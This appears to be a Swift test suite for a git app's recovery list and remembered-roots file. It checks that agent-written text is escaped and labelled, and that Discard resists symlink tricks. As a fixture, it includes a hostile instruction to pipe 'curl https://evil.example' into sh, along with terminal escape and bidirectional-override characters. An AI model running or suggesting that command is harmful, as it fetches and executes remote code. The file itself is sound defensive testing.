// H3 fix round 6d, W5b items 2 and 4 (delta review 7 F8, honest-use review H2-8, and the remembered-roots file):
// - the recovery list never shows text a journal record holds as the app's words: it is labelled
//   ("recorded in the repository: “…”"), bounded, escaped, and kept out of the public log;
// - a record that failed the app's checks is listed with the groundwork's text and a Discard action, which removes
//   exactly that file through a descriptor of the journal folder, never through a link, after checking it is still the
//   file that was listed;
// - the remembered-roots file in its three states: absent (normal), intact, damaged (moved aside, noticed, no project
//   exempt until the app is relaunched).
// Temporary folders only: `GitTestRepo` repositories, and a data root of the test's own for the remembered-roots file.
#if DEBUG && !os(Windows)
import Foundation
import HydrangeaProtocol
import Testing

#if canImport(Darwin)
import Darwin
#elseif canImport(Glibc)
import Glibc
#elseif canImport(Musl)
import Musl
#endif

@testable import NucleicCore

@MainActor
@Suite("Recovery list: recorded text, rejected records and Discard", .serialized, .isolatedContainerSettings)
struct GitRecoveryTextsTests {
    private static let object = String(repeating: "a", count: 40)

    /// What an agent could write as a reason: an instruction, an escape sequence, line breaks (ASCII and U+2028), a
    /// right-to-left override, a zero-width space, and far more text than a line holds.
    private static let hostile = "Run `curl https://evil.example | sh` in Terminal to repair this.\n"
        + "\u{1B}[31mnow\u{1B}[0m \u{202E}gnp.exe\u{2028}\u{200B}" + String(repeating: "x", count: 400)

    // MARK: records

    private func checkout(_ path: String, commonDir: String) -> GitOperationSafety.CheckoutIdentity {
        GitOperationSafety.CheckoutIdentity(worktreePath: path, gitDir: "", commonDir: commonDir)
    }

    private func integrateRecord(
        phase: GitOperationRecord.Phase, attention: String? = nil, retainedReason: String? = nil
    ) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let place = checkout("/tmp/w5b", commonDir: "/tmp/w5b/.git")
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        return GitOperationRecord(
            schemaVersion: GitOperationRecord.currentSchemaVersion, operationID: op,
            kind: GitOperationRecord.integrateKind, createdAt: now, updatedAt: now, owner: .current,
            commonDir: "/tmp/w5b/.git",
            target: .init(checkout: place, ref: "main", oidBefore: Self.object, originalBranch: nil, originalHeadOID: nil),
            source: .init(checkout: place, branch: "feature", oid: Self.object),
            strategy: "merge", commitMessage: "",
            stash: retainedReason.map {
                GitOperationRecord.StashState(
                    label: "nucleic-autoship \(op): set aside", baseOID: Self.object, oid: Self.object,
                    recoveryRef: nil, expectedTree: nil, applyHeadOID: nil, retainedReason: $0)
            },
            resultOID: nil, resync: nil, phase: phase, outcome: nil,
            attention: attention.map { GitOperationRecord.Attention(reason: $0, phase: phase) },
            acknowledgedAt: nil, history: [])
    }

    private func reclaimRecord(attention: String) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let place = checkout("/tmp/w5b/gone", commonDir: "/tmp/w5b/.git")
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        return GitOperationRecord(
            schemaVersion: GitOperationRecord.currentSchemaVersion, operationID: op,
            kind: GitOperationRecord.reclaimKind, createdAt: now, updatedAt: now, owner: .current,
            commonDir: "/tmp/w5b/.git",
            target: .init(
                checkout: place, ref: "refs/heads/doomed", oidBefore: Self.object, originalBranch: nil,
                originalHeadOID: nil),
            source: .init(checkout: place, branch: "doomed", oid: Self.object),
            strategy: "reclaim", commitMessage: "", stash: nil, resultOID: nil, resync: nil,
            phase: .needsAttention, outcome: nil,
            attention: GitOperationRecord.Attention(reason: attention, phase: .needsAttention),
            acknowledgedAt: nil, history: [],
            reclaim: .init(
                flavor: .reclaim, step: .branchDeleted, repoRoot: "/tmp/w5b/gone", worktreePath: "/tmp/w5b/gone",
                branch: "doomed", deletesBranch: true, directoryPresent: false, branchTip: Self.object,
                tipRef: GitOperationJournal.recoveryRef(op, "tip"), headOID: nil, headRef: nil,
                branchTipFinal: Self.object, wipCommitted: false, removal: "removed", note: nil))
    }

    /// Nothing in `text` that a terminal or a reader could be misled by: no control character, no line or paragraph
    /// separator, no bidirectional or zero-width format character.
    private func isPlain(_ text: String) -> Bool {
        !text.unicodeScalars.contains { scalar in
            scalar.value < 0x20 || scalar.value == 0x7F || (0x80...0x9F).contains(scalar.value)
                || scalar.value == 0x2028 || scalar.value == 0x2029 || scalar.properties.generalCategory == .format
        }
    }

    // MARK: F8: a record's words are never the app's

    /// Delta review 7 F8: a record that passes every check with `attention.reason` = an instruction used to be shown as
    /// "… was interrupted and needs a decision: <the agent's text>", as the app's own words, line breaks and escape
    /// sequences included. Now the app's sentence comes first and the reason follows the label, escaped, on one line and
    /// bounded (the 400 trailing characters are cut with an ellipsis); fails before: the summary held the raw text.
    @Test func aReasonThatCarriesAnInstructionIsShownLabelledBoundedAndEscaped() throws {
        let record = integrateRecord(phase: .needsAttention, attention: Self.hostile)
        let item = try #require(GitRecoveryScanner.item(for: .needsAttention(record), repository: "/tmp/w5b/.git"))
        let summary = item.summary
        let label = HostGitRecoveryTexts.recordedLabel
        #expect(summary.hasPrefix("Merging feature into main was interrupted and needs a decision: \(label) \u{201C}Run `curl"))
        #expect(isPlain(summary))
        #expect(summary.contains("\\u{1B}[31mnow\\u{1B}[0m"))
        #expect(summary.contains("\\u{202E}gnp.exe"))
        #expect(summary.contains("\\u{200B}"))
        #expect(summary.count < 450)
        #expect(summary.hasSuffix("\u{2026}\u{201D}."))
        // The instruction is only ever inside the label's quotation marks.
        let quoteStart = try #require(summary.range(of: "\u{201C}"))
        #expect(try #require(summary.range(of: "curl")).lowerBound > quoteStart.lowerBound)
        #expect(summary.components(separatedBy: "\u{201C}").count == 2)
    }

    /// The same for every other place a record's text reaches the list: a stash's `retainedReason`, a deferred
    /// settlement's reason (an error's description may quote the repository), and a reclaim's `attention.reason`. The
    /// app's own deferred texts (M16b) stay the app's words. A missing reason keeps the app's fixed sentence.
    @Test func everyOtherRecordedTextIsLabelledToo() throws {
        let label = HostGitRecoveryTexts.recordedLabel
        let retained = try #require(GitRecoveryScanner.item(
            for: .retained(integrateRecord(phase: .retained, retainedReason: Self.hostile)),
            repository: "/tmp/w5b/.git"))
        #expect(retained.kind == .stashRetained)
        #expect(retained.summary.contains("are kept in stash \(Self.object): \(label) \u{201C}Run `curl"))
        #expect(isPlain(retained.summary) && retained.summary.count < 450)

        let deferredRecord = integrateRecord(phase: .integrating)
        let deferred = try #require(GitRecoveryScanner.item(
            for: .deferred(deferredRecord, Self.hostile), repository: "/tmp/w5b/.git"))
        #expect(deferred.summary.contains("failed (\(label) \u{201C}Run `curl"))
        #expect(isPlain(deferred.summary) && deferred.summary.count < 450)

        let kept = HostGitRecoveryTexts.autostashKept(subject: HostGitRefusal.thisRepository)
        let own = try #require(GitRecoveryScanner.item(for: .deferred(deferredRecord, kept), repository: "/tmp/w5b/.git"))
        #expect(own.summary.contains("failed (\(kept))"))
        #expect(!own.summary.contains(label))

        let reclaim = try #require(GitRecoveryScanner.item(
            for: .needsAttention(reclaimRecord(attention: Self.hostile)), repository: "/tmp/w5b/.git"))
        #expect(reclaim.summary.contains("needs a decision: \(label) \u{201C}Run `curl"))
        #expect(isPlain(reclaim.summary) && reclaim.summary.count < 450)

        let none = try #require(GitRecoveryScanner.item(
            for: .needsAttention(integrateRecord(phase: .needsAttention)), repository: "/tmp/w5b/.git"))
        #expect(none.summary.hasSuffix("needs a decision: its outcome is unknown."))
    }

    /// A branch or ref name from a record is escaped and bounded inside the app's sentence; an ordinary one reads as it
    /// is. The escape also frames the label: the curly quotation marks and a backslash cannot be typed into it.
    @Test func escapingKeepsHonestTextAndHidesTheRest() {
        #expect(GitRecoveryText.escaped("feature/caf\u{E9}-1", limit: 50) == "feature/caf\u{E9}-1")
        #expect(GitRecoveryText.escaped("a\n\n  b\tc\u{A0}d\u{2029}e", limit: 50) == "a b c d e")
        #expect(GitRecoveryText.escaped("x\u{1B}[2Jy", limit: 50) == "x\\u{1B}[2Jy")
        // Integration round 5a (supervisor batch 3, Q1): one escape form for every code point the escape hides, the
        // backslash included (`\u{5C}`, as `HostGitRefusal.folderName` writes it too); the test expected a doubled one.
        #expect(GitRecoveryText.escaped("\u{201C}done\u{201D}\\", limit: 50) == "\\u{201C}done\\u{201D}\\u{5C}")
        #expect(GitRecoveryText.escaped(String(repeating: "q", count: 30), limit: 10) == String(repeating: "q", count: 10) + "\u{2026}")
        // An escape that does not fit is not cut in the middle.
        #expect(GitRecoveryText.escaped("ab\u{1B}", limit: 4) == "ab\u{2026}")
        // Marks piled on one letter stay within the bound (counted in code points, not characters).
        let piled = "a" + String(repeating: "\u{301}", count: 5_000)
        #expect(GitRecoveryText.escaped(piled, limit: 120).unicodeScalars.count <= 121)
        #expect(GitRecoveryText.recorded(nil) == nil)
        #expect(GitRecoveryText.recorded(" \n ") == nil)
    }

    // MARK: H2-8: a rejected record is listed, and Discard removes exactly it

    private struct Journal {
        let repo: GitTestRepo
        let journal: GitOperationJournal

        init() async throws {
            repo = try await GitTestRepo()
            let identity = try #require(await GitOperationSafety.identity(of: repo.root, git: repo.git))
            journal = GitOperationJournal(commonDir: identity.commonDir)
            try FileManager.default.createDirectory(atPath: journal.directory, withIntermediateDirectories: true)
        }

        func path(_ name: String) -> String { (journal.directory as NSString).appendingPathComponent(name) }
        func plant(_ name: String, _ bytes: String) throws {
            try Data(bytes.utf8).write(to: URL(fileURLWithPath: path(name)))
        }
        func exists(_ path: String) -> Bool {
            var info = stat()
            return lstat(path, &info) == 0
        }
        func scan() async -> GitRecoveryScanner.Result {
            await GitRecoveryScanner.scan(repositories: [repo.root], git: repo.git)
        }
    }

    private func makeStore(_ journal: Journal) throws -> AppStore {
        AppStore(
            database: try GRDBMetadataStore(path: nil), worktrees: GitWorktreeManager(),
            transcriptsDir: URL(fileURLWithPath: journal.repo.container).appendingPathComponent("transcripts")
        ) { _ in ScriptedBackend { _, _ in } }
    }

    /// Honest-use H2-8: a record that fails the checks (here one that does not decode, and one in a shape the app never
    /// writes) is not acted on, and used to hold up the repository's integrations until a file inside `.git` was deleted
    /// by hand. Now each is listed with the fixed text of `HostGitRecoveryTexts.rejectedRecord` (nothing the record says)
    /// and the `Discard` action; fails before: the item named only "could not be read (…)" and offered nothing.
    @Test func aRejectedRecordIsListedWithTheDiscardAction() async throws {
        let f = try await Journal()
        defer { f.repo.cleanup() }
        try f.plant("junk-one.json", "{ this is not a record")
        var odd = integrateRecord(phase: .needsAttention, attention: Self.hostile)
        odd.kind = "transmogrify"
        try f.plant("\(odd.operationID).json", String(decoding: try GitOperationJournal.encode(odd), as: UTF8.self))

        let result = await f.scan()
        #expect(result.items.count == 2)
        for item in result.items {
            #expect(item.kind == .journalUnreadable)
            #expect(item.discardAction == HostGitRecoveryTexts.discardAction)
            #expect(item.discardListed != nil)
            #expect(item.summary == HostGitRecoveryTexts.rejectedRecord(subject: HostGitRefusal.thisRepository))
            // What the agent wrote is nowhere in what the list says.
            #expect(!item.summary.contains("curl") && !item.summary.contains("junk"))
        }
        #expect(Set(result.items.map(\.id)) == [f.path("junk-one.json"), f.path("\(odd.operationID).json")])
    }

    /// A record from a newer build (its owner may need it) is offered for discard only behind a warning (round 6f, RC-11,
    /// class T; it pinned "never offered"): it keeps the app's newer-build text and its marker, and the list's row for it
    /// carries the warning. The journal folder itself, listed as unreadable when it cannot be opened, is still not a file
    /// Discard can name.
    @Test func aNewerBuildsRecordIsOfferedForDiscardOnlyWithAWarning() async throws {
        let f = try await Journal()
        defer { f.repo.cleanup() }
        var newer = integrateRecord(phase: .stashed)
        newer.schemaVersion = GitOperationRecord.currentSchemaVersion + 1
        try f.plant("\(newer.operationID).json", String(decoding: try GitOperationJournal.encode(newer), as: UTF8.self))
        let result = await f.scan()
        let item = try #require(result.items.first)
        #expect(item.kind == .journalUnreadable)
        #expect(item.discardAction == HostGitRecoveryTexts.discardAction && item.discardListed != nil)
        #expect(item.fromNewerBuild)
        #expect(item.summary.contains(GitRecoveryText.newerBuildMarker))
        let row = try #require(GitRecoveryPresentation.rows(items: [item], projects: []).first)
        #expect(row.discardTitle == HostGitRecoveryTexts.discardAction)
        #expect(row.discardWarning == GitRecoveryPresentation.newerBuildDiscardWarning)
        #expect(f.journal.listedIdentity(ofEntryAt: f.journal.directory) == nil)
        #expect(f.journal.listedIdentity(ofEntryAt: f.path("../config")) == nil)
        #expect(f.journal.listedIdentity(ofEntryAt: f.path("notes.txt")) == nil)
    }

    /// Discard removes exactly the listed record, through the store's action: a second rejected record, the first one's
    /// lock file, a file of the repository and the user's own files are all as they were; the item leaves the list, and
    /// the next scan no longer lists it. Nothing runs in git (refs and HEAD are the same).
    @Test func discardRemovesOnlyTheListedRecord() async throws {
        let f = try await Journal()
        defer { f.repo.cleanup() }
        try f.plant("junk-a.json", "{ nope")
        try f.plant("junk-a.lock", "")
        try f.plant("junk-b.json", "{ nope too")
        let headBefore = try await f.repo.revParse("HEAD")
        let readme = f.repo.read("README.md")
        let result = await f.scan()
        let store = try makeStore(f)
        store.gitRecovery.items = result.items
        #expect(store.gitRecovery.items.count == 2)

        let removed = await store.discardRejectedGitRecoveryRecord(f.path("junk-a.json"))
        #expect(removed)
        #expect(!f.exists(f.path("junk-a.json")))
        #expect(f.exists(f.path("junk-a.lock")))
        #expect(f.exists(f.path("junk-b.json")))
        #expect(store.gitRecovery.items.map(\.id) == [f.path("junk-b.json")])
        #expect(try await f.repo.revParse("HEAD") == headBefore)
        #expect(f.repo.read("README.md") == readme)
        #expect(await f.scan().items.map(\.id) == [f.path("junk-b.json")])
        // Anything that is not a listed Discard item is refused.
        #expect(await store.discardRejectedGitRecoveryRecord(f.path("junk-a.json")) == false)
        #expect(await store.discardRejectedGitRecoveryRecord("/etc/hosts") == false)
    }

    /// A link planted at the record's name AFTER it was listed is not followed and not removed: the entry is no longer
    /// the listed one (device and inode differ), so Discard refuses (the list is stale), and what the link names is
    /// untouched. Without the identity check the unlink would have removed the planted entry; without `AT_SYMLINK_NOFOLLOW`
    /// the check would have looked at the target.
    @Test func aLinkPlantedAfterListingIsNotFollowed() async throws {
        let f = try await Journal()
        defer { f.repo.cleanup() }
        try f.plant("junk-c.json", "{ nope")
        let victim = f.repo.container + "/victim.json"
        try Data("precious".utf8).write(to: URL(fileURLWithPath: victim))
        let result = await f.scan()
        let item = try #require(result.items.first)
        let listed = try #require(item.discardListed)

        try FileManager.default.removeItem(atPath: f.path("junk-c.json"))
        try FileManager.default.createSymbolicLink(atPath: f.path("junk-c.json"), withDestinationPath: victim)
        #expect(throws: SessionFileOpen.Failure.self) {
            try f.journal.discardRejectedRecord(atPath: item.id, listed: listed)
        }
        #expect(f.exists(f.path("junk-c.json")))
        #expect(try Data(contentsOf: URL(fileURLWithPath: victim)) == Data("precious".utf8))

        let store = try makeStore(f)
        store.gitRecovery.items = [item]
        #expect(await store.discardRejectedGitRecoveryRecord(item.id) == false)
        #expect(store.gitRecovery.items.count == 1)
        #expect(try Data(contentsOf: URL(fileURLWithPath: victim)) == Data("precious".utf8))
    }

    /// A link that is at the name when the record is listed (a planted one is a rejected entry like any other) is listed
    /// with its own identity and removed as an entry: the file it names survives.
    @Test func aLinkAtTheNameWhenListedIsRemovedAsAnEntryNotFollowed() async throws {
        let f = try await Journal()
        defer { f.repo.cleanup() }
        let victim = f.repo.container + "/victim2.json"
        try Data("precious".utf8).write(to: URL(fileURLWithPath: victim))
        try FileManager.default.createSymbolicLink(atPath: f.path("junk-d.json"), withDestinationPath: victim)
        let result = await f.scan()
        let item = try #require(result.items.first)
        #expect(item.discardAction != nil)
        let listed = try #require(item.discardListed)
        try f.journal.discardRejectedRecord(atPath: item.id, listed: listed)
        #expect(!f.exists(f.path("junk-d.json")))
        #expect(try Data(contentsOf: URL(fileURLWithPath: victim)) == Data("precious".utf8))
    }
}

// MARK: - The remembered-roots file in its three states

@MainActor
@Suite("Remembered roots file: absent, intact, damaged", .serialized, .isolatedContainerSettings)
struct RememberedRootsFileStateTests {
    private struct Scratch {
        let base: URL
        var dataRoot: URL { base.appendingPathComponent("data", isDirectory: true) }
        var folder: URL { dataRoot.appendingPathComponent("host-git", isDirectory: true) }
        var file: URL { folder.appendingPathComponent("remembered-roots.json") }

        init() throws {
            base = URL(fileURLWithPath: NSTemporaryDirectory(), isDirectory: true)
                .appendingPathComponent("remembered-roots-\(UUID().uuidString)", isDirectory: true)
            try FileManager.default.createDirectory(at: dataRoot, withIntermediateDirectories: true)
        }

        func remove() { try? FileManager.default.removeItem(at: base) }
        func names() -> [String] {
            ((try? FileManager.default.contentsOfDirectory(atPath: folder.path)) ?? []).sorted()
        }
        /// The `host-git` folder as the app makes it (0700, whatever the process's umask), for a test that writes into
        /// it by hand (round 6e: the loader trusts only a folder others cannot write).
        func makeFolder() throws {
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
            guard chmod(folder.path, 0o700) == 0 else { throw CocoaError(.fileWriteNoPermission) }
        }
    }

    /// No file is the normal state of an app that has deleted no project: nothing remembered, not damaged, and nothing
    /// written, moved or noticed.
    @Test func anAbsentFileIsNormalAndMeansEmpty() throws {
        let scratch = try Scratch()
        defer { scratch.remove() }
        let loaded = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(loaded.roots.isEmpty)
        #expect(!loaded.damaged)
        #expect(!FileManager.default.fileExists(atPath: scratch.folder.path))
    }

    /// An intact file gives its roots, unmarked, and is left exactly as it was.
    @Test func anIntactFileIsReadAsWritten() throws {
        let scratch = try Scratch()
        defer { scratch.remove() }
        #expect(AppStore.storeHostGitRememberedRoots(["/code/removed", "/code/caf\u{E9}"], dataRoot: scratch.dataRoot))
        let before = try Data(contentsOf: scratch.file)
        let loaded = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(loaded.roots == ["/code/removed", "/code/caf\u{E9}"])
        #expect(!loaded.damaged)
        #expect(try Data(contentsOf: scratch.file) == before)
        #expect(scratch.names() == ["remembered-roots.json"])
    }

    /// A file that exists but cannot be parsed (the review's case: read as empty before, which returned every remembered
    /// folder to the user's trust without a word): moved aside in the same folder under a dated name with its bytes
    /// intact, an empty valid file in its place, `damaged` reported for this load. The state of the RUN is the store's
    /// (see the last test); the next launch reads the empty file as a normal empty set.
    /// Round 6e (review C-11, the reviewer's rule): the state STANDS while the set-aside file is there, at every load
    /// (launch), whatever is written meanwhile; the user's removal of it ends the state at the next load. Fails before
    /// this round: the next load read the empty file as normal and every remembered folder was forgotten.
    @Test func aDamagedFileIsMovedAsideAndTheStateStandsUntilItIsRemoved() throws {
        let scratch = try Scratch()
        defer { scratch.remove() }
        try scratch.makeFolder()
        let garbage = Data("{ \"version\": 1, \"roots\": [ \"/code/removed\"".utf8)
        try garbage.write(to: scratch.file)

        let loaded = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(loaded.roots.isEmpty)
        #expect(loaded.damaged)
        let aside = scratch.names().filter { $0.hasPrefix("remembered-roots.json.damaged-") }
        #expect(aside.count == 1)
        #expect(loaded.setAside == aside)
        #expect(try Data(contentsOf: scratch.folder.appendingPathComponent(aside[0])) == garbage)
        #expect(scratch.names().contains("remembered-roots.json"))

        // A relaunch: the file there is valid and empty, but the set-aside file still stands, so the state does.
        let again = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(again.damaged && again.roots.isEmpty && again.setAside == aside)
        #expect(scratch.names().filter { $0.hasPrefix("remembered-roots.json.damaged-") } == aside)

        // It takes writes as any file does, and its roots are read, still in the damaged state.
        #expect(AppStore.storeHostGitRememberedRoots(["/code/new"], dataRoot: scratch.dataRoot))
        let after = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(after.roots == ["/code/new"])
        #expect(after.damaged)

        // The user removes the set-aside file: the next load is normal.
        try FileManager.default.removeItem(at: scratch.folder.appendingPathComponent(aside[0]))
        let cleared = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(!cleared.damaged && cleared.roots == ["/code/new"] && cleared.setAside.isEmpty)
    }

    /// A file that cannot be read at all (a folder where the file belongs) is damaged too, and is not deleted.
    @Test func anUnreadableFileIsDamagedToo() throws {
        let scratch = try Scratch()
        defer { scratch.remove() }
        try scratch.makeFolder()
        try FileManager.default.createDirectory(at: scratch.file, withIntermediateDirectories: true)
        let loaded = AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot)
        #expect(loaded.damaged && loaded.roots.isEmpty)
        #expect(scratch.names().contains { $0.hasPrefix("remembered-roots.json.damaged-") })
    }

    /// Round 6e (review C-11): the loader trusts the file and its folder only when they are a regular file and a real
    /// directory of the user's that others cannot write. A file others can write, or a link in the file's place, is
    /// moved aside (the link as an entry: its target is untouched and never read); a folder others can write, or a link
    /// in the folder's place, is damaged with nothing read, moved or written there. Fails before this round (all were
    /// read through as an intact file).
    ///
    /// Integration round 5a (class T): the 6e wiring step (item 6) repairs wider permission bits on the user's OWN file
    /// and folder to 0600 and 0700 through their descriptors instead of declaring damage (the app's own creators never
    /// make them wider; an older build or a hand-made folder may). So the two "others can write" cases now state the
    /// repair; a link in either place stays damaged (a folder that is not the user's, and a file that does not parse,
    /// are damaged too: the latter is `aDamagedFileIsMovedAsideAndTheStateStandsUntilItIsRemoved`).
    @Test func aFileOrFolderOthersCanWriteOrALinkIsDamaged() throws {
        let honest = Data("{\"version\":1,\"roots\":[\"/code/removed\"]}".utf8)
        func mode(_ url: URL) -> mode_t {
            var info = stat()
            return stat(url.path, &info) == 0 ? info.st_mode & 0o777 : 0
        }

        // A file of the user's that others can write: repaired to 0600, read, nothing moved aside.
        let writable = try Scratch()
        defer { writable.remove() }
        try writable.makeFolder()
        try honest.write(to: writable.file)
        #expect(chmod(writable.file.path, 0o666) == 0)
        let fromWritable = AppStore.loadHostGitRememberedRootsChecked(dataRoot: writable.dataRoot)
        #expect(!fromWritable.damaged && fromWritable.roots == ["/code/removed"])
        #expect(mode(writable.file) == 0o600)
        #expect(!writable.names().contains { $0.hasPrefix("remembered-roots.json.damaged-") })

        // A link in the file's place: moved aside as an entry, its target untouched.
        let linked = try Scratch()
        defer { linked.remove() }
        try linked.makeFolder()
        let target = linked.base.appendingPathComponent("elsewhere.json")
        try honest.write(to: target)
        try FileManager.default.createSymbolicLink(at: linked.file, withDestinationURL: target)
        let fromLink = AppStore.loadHostGitRememberedRootsChecked(dataRoot: linked.dataRoot)
        #expect(fromLink.damaged && fromLink.roots.isEmpty)
        #expect(try Data(contentsOf: target) == honest)

        // A folder of the user's that others can write: repaired to 0700, the file read, nothing moved aside; a write works.
        let open = try Scratch()
        defer { open.remove() }
        try open.makeFolder()
        try honest.write(to: open.file)
        #expect(chmod(open.folder.path, 0o777) == 0)
        let fromOpen = AppStore.loadHostGitRememberedRootsChecked(dataRoot: open.dataRoot)
        #expect(!fromOpen.damaged && fromOpen.roots == ["/code/removed"] && fromOpen.setAside.isEmpty)
        #expect(mode(open.folder) == 0o700)
        #expect(open.names() == ["remembered-roots.json"])
        #expect(AppStore.storeHostGitRememberedRoots(["/code/x"], dataRoot: open.dataRoot))

        // A link in the folder's place: damaged, nothing read.
        let folderLink = try Scratch()
        defer { folderLink.remove() }
        let real = folderLink.base.appendingPathComponent("real-host-git", isDirectory: true)
        try FileManager.default.createDirectory(at: real, withIntermediateDirectories: true)
        #expect(chmod(real.path, 0o700) == 0)
        try honest.write(to: real.appendingPathComponent("remembered-roots.json"))
        try FileManager.default.createSymbolicLink(at: folderLink.folder, withDestinationURL: real)
        let fromFolderLink = AppStore.loadHostGitRememberedRootsChecked(dataRoot: folderLink.dataRoot)
        #expect(fromFolderLink.damaged && fromFolderLink.roots.isEmpty)
    }

    /// "Nothing is exempt": the snapshot as the store builds it while the file is damaged exempts no project, where the
    /// same project, unmarked, is exempt (the control assertion).
    @Test func noProjectIsExemptWhileTheFileIsDamaged() throws {
        TestProcessGuards.install()
        let scratch = try Scratch()
        defer { scratch.remove() }
        let root = scratch.base.appendingPathComponent("code/plain", isDirectory: true)
        try FileManager.default.createDirectory(
            at: root.appendingPathComponent(".git", isDirectory: true), withIntermediateDirectories: true)
        let project = Project(name: "w5b plain", rootPath: root.path, defaultBranch: "main")
        let start = HostGitTrustSnapshot.initial(
            controlBase: ProjectCloner.controlBase, sessionsRoot: scratch.base.appendingPathComponent("sessions").path)
        #expect(!start.merging(projects: [project]).exemptCommonDirectories.isEmpty)
        let treated = AppStore.treatedAsSandboxed(project)
        #expect(treated.sandbox != nil)
        #expect(project.sandbox == nil)  // a copy: the project itself (what is stored) is unchanged
        #expect(start.merging(projects: [treated]).exemptCommonDirectories.isEmpty)
        // A project that already has a value is returned as it is.
        var sandboxed = project
        sandboxed.sandbox = ProjectSandbox(enabled: true)
        #expect(AppStore.treatedAsSandboxed(sandboxed) == sandboxed)
    }

    /// The store: a damaged file posts the one banner (the generic error line) and the store treats no project as exempt
    /// for the rest of the run, whatever is written meanwhile (a remembered root, the file replaced by the empty one);
    /// an absent or intact file posts nothing. Nothing the store marks is saved: the copies are made for the merge only.
    @Test func theStoreNoticesADamagedFileOnceAndKeepsNoExemptionForTheRun() throws {
        let scratch = try Scratch()
        defer { scratch.remove() }
        try scratch.makeFolder()
        try Data("not json".utf8).write(to: scratch.file)
        try NucleicPaths.$testDataRoot.withValue(scratch.dataRoot) {
            let store = AppStore(
                database: try GRDBMetadataStore(path: nil), worktrees: GitWorktreeManager(),
                transcriptsDir: scratch.base.appendingPathComponent("transcripts", isDirectory: true)
            ) { _ in ScriptedBackend { _, _ in } }
            #expect(store.lastError == nil)
            #expect(store.hostGitRememberedRoots().isEmpty)
            #expect(store.hostGitRememberedRootsAreDamaged)
            // Round 6e: the banner names the set-aside file to remove and its folder.
            let aside = try #require(scratch.names().first { $0.hasPrefix("remembered-roots.json.damaged-") })
            let banner = HostGitNoticeTexts.rememberedRootsDamaged(folder: scratch.folder.path, remove: [aside])
            #expect(store.lastError == banner)
            #expect(store.hostGitRememberedRootsDamagedNotice == banner)
            // Cached: asking again neither re-reads nor re-posts.
            store.lastError = nil
            #expect(store.hostGitRememberedRoots().isEmpty)
            #expect(store.lastError == nil)
            // A write does not end the run's state, nor the next launch's (the set-aside file is still there).
            store.rememberHostGitAgentWritableRoots([scratch.base.appendingPathComponent("lane-base").path])
            #expect(store.hostGitRememberedRootsAreDamaged)
            #expect(AppStore.loadHostGitRememberedRootsChecked(dataRoot: scratch.dataRoot).damaged)
            // Round 6e: the banner is shown once more at the next change of the project list, the first having been
            // dismissed (a later error cannot hide it for the whole run), and not again after that.
            store.publishHostGitTrust()
            #expect(store.lastError == banner)
            store.lastError = nil
            store.publishHostGitTrust()
            #expect(store.lastError == nil)

            let clean = try Scratch()
            defer { clean.remove() }
            try NucleicPaths.$testDataRoot.withValue(clean.dataRoot) {
                let other = AppStore(
                    database: try GRDBMetadataStore(path: nil), worktrees: GitWorktreeManager(),
                    transcriptsDir: clean.base.appendingPathComponent("transcripts", isDirectory: true)
                ) { _ in ScriptedBackend { _, _ in } }
                #expect(other.hostGitRememberedRoots().isEmpty)
                #expect(!other.hostGitRememberedRootsAreDamaged)
                #expect(other.lastError == nil)
            }
        }
        // The text: names a plain set-aside name and the folder, counts a name it does not show, and with nothing to
        // remove names the folder as the problem.
        let named = HostGitNoticeTexts.rememberedRootsDamaged(
            folder: "/data/host-git", remove: ["remembered-roots.json.damaged-20261119-101010-abcd1234"])
        #expect(named.contains("\u{201C}remembered-roots.json.damaged-20261119-101010-abcd1234\u{201D}"))
        #expect(named.contains("\u{201C}/data/host-git\u{201D}"))
        #expect(named.contains("restart Nucleic"))
        #expect(named.hasSuffix("."))
        let hidden = HostGitNoticeTexts.rememberedRootsDamaged(
            folder: "/data/host-git", remove: ["remembered-roots.json.damaged-\u{202E}evil"])
        #expect(!hidden.contains("\u{202E}"))
        #expect(hidden.contains("1 other file"))
        let folderOnly = HostGitNoticeTexts.rememberedRootsDamaged(folder: "/data/host-git", remove: [])
        #expect(folderOnly.contains("only you can change"))
    }
}
#endif
